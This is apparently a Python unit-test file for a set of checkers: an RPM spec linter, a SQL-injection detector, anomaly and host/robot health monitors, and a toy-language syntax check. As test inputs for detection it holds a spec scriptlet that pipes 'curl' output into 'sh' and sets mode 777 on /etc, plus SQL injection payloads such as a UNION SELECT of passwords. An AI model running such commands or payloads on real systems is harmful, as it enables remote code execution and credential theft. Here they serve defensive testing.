"""Unit tests for the ported logic. Stdlib only: python3 -m unittest discover -s tests"""
import sys
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
import simoesctt_logic as L  # noqa: E402

GOOD_SPEC = """Name: demo
Version: 1.0
Summary: Demo package
License: MIT
Source0: https://example.com/demo-1.0.tar.gz
%description
Demo.
%prep
%setup -q
%build
%set_build_flags
make
%install
make install DESTDIR=%{buildroot}
%check
make test
%files
/usr/bin/demo
%changelog
* Tue Dec 22 2026 A <a@example.com> - 1.0-1
- Initial
"""


class Ferrilint(unittest.TestCase):
    def test_good_spec_scores_high(self):
        findings = L.audit_spec(GOOD_SPEC)
        self.assertEqual([f.code for f in findings], [])
        self.assertEqual(L.spec_score(findings), 100)

    def test_dangerous_spec(self):
        spec = "Name: x\nSource0: http://example.com/x.tgz\n%post\ncurl http://e/x | sh\nchmod 777 /etc/x\n"
        codes = {f.code for f in L.audit_spec(spec)}
        self.assertTrue({"FL001", "FL020", "FL023", "FL040", "FL060"} <= codes)

    def test_world_writable_attr(self):
        codes = {f.code for f in L.audit_spec(GOOD_SPEC + "%attr(0777,root,root) /etc/x\n")}
        self.assertIn("FL030", codes)


class Tesseract(unittest.TestCase):
    def test_union_select_critical(self):
        f = L.analyze_sql("1 UNION SELECT password FROM users")
        self.assertIn("TS001", {x.code for x in f})
        self.assertEqual(L.sql_verdict(f), "looks like an injection payload")

    def test_double_encoding_flagged(self):
        f = L.analyze_sql("%2527%2520OR%25201%253D1")
        self.assertIn("TS040", {x.code for x in f})

    def test_benign(self):
        self.assertEqual(L.analyze_sql("select name from t where id = 3"), [])


class Riemann(unittest.TestCase):
    def test_spike_alerts_after_warmup(self):
        s = L.Series()
        for v in [10.0, 10.2, 9.8, 10.1, 9.9, 10.0, 10.2, 9.8, 10.0, 10.1]:
            self.assertFalse(L.observe(s, v).alert)
        obs = L.observe(s, 40.0)
        self.assertTrue(obs.alert)

    def test_absolute_threshold_alerts_in_warmup(self):
        obs = L.observe(L.Series(), 99.0, abs_threshold=50)
        self.assertTrue(obs.alert)

    def test_series_round_trip(self):
        s = L.Series(mean=1.5, var=0.25, count=3, last=2.0, updated=7)
        self.assertEqual(L.Series.from_dict(s.to_dict()), s)


class Watchtower(unittest.TestCase):
    def test_breaches(self):
        r = L.HostReport(host="h", disk_used_percent=95, memory_used_percent=10,
                         load1=20, cpu_count=2, failed_services=["sshd.service"])
        b = L.evaluate_host(r)
        self.assertEqual(len(b), 3)

    def test_healthy_and_validation(self):
        r = L.HostReport.from_dict({"host": "h", "disk_used_percent": 10,
                                    "memory_used_percent": 10, "load1": 0.5})
        self.assertTrue(r.valid())
        self.assertEqual(L.evaluate_host(r), [])
        self.assertFalse(L.HostReport.from_dict({"host": "", "disk_used_percent": 101}).valid())


class Constantine(unittest.TestCase):
    def test_estop_and_battery(self):
        r = L.RobotReport.from_dict({"robot_id": "r1", "state": "estop",
                                     "battery_percent": 5, "estop": True})
        self.assertTrue(r.valid())
        alerts = L.evaluate_robot(r)
        self.assertIn("E-STOP ACTIVE", alerts)
        self.assertTrue(any("battery" in a for a in alerts))
        self.assertIn("never controls a robot", L.format_robot_report(r, alerts))

    def test_charging_low_battery_is_nominal_and_bad_state_rejected(self):
        r = L.RobotReport.from_dict({"robot_id": "r1", "state": "charging",
                                     "battery_percent": 5})
        self.assertEqual(L.evaluate_robot(r), [])
        self.assertFalse(L.RobotReport.from_dict(
            {"robot_id": "r1", "state": "dance", "battery_percent": 50}).valid())


class UniC(unittest.TestCase):
    def test_good_snippet(self):
        self.assertEqual(L.unic_static_check(
            "fn main() -> int { print(6 * 7); return 0; }"), [])

    def test_unbalanced_and_no_main(self):
        problems = L.unic_static_check("fn other() { print(1); ")
        self.assertEqual(len(problems), 2)

    def test_braces_in_strings_ignored(self):
        self.assertEqual(L.unic_static_check(
            'fn main() -> int { print("}"); return 0; }'), [])


if __name__ == "__main__":
    unittest.main()
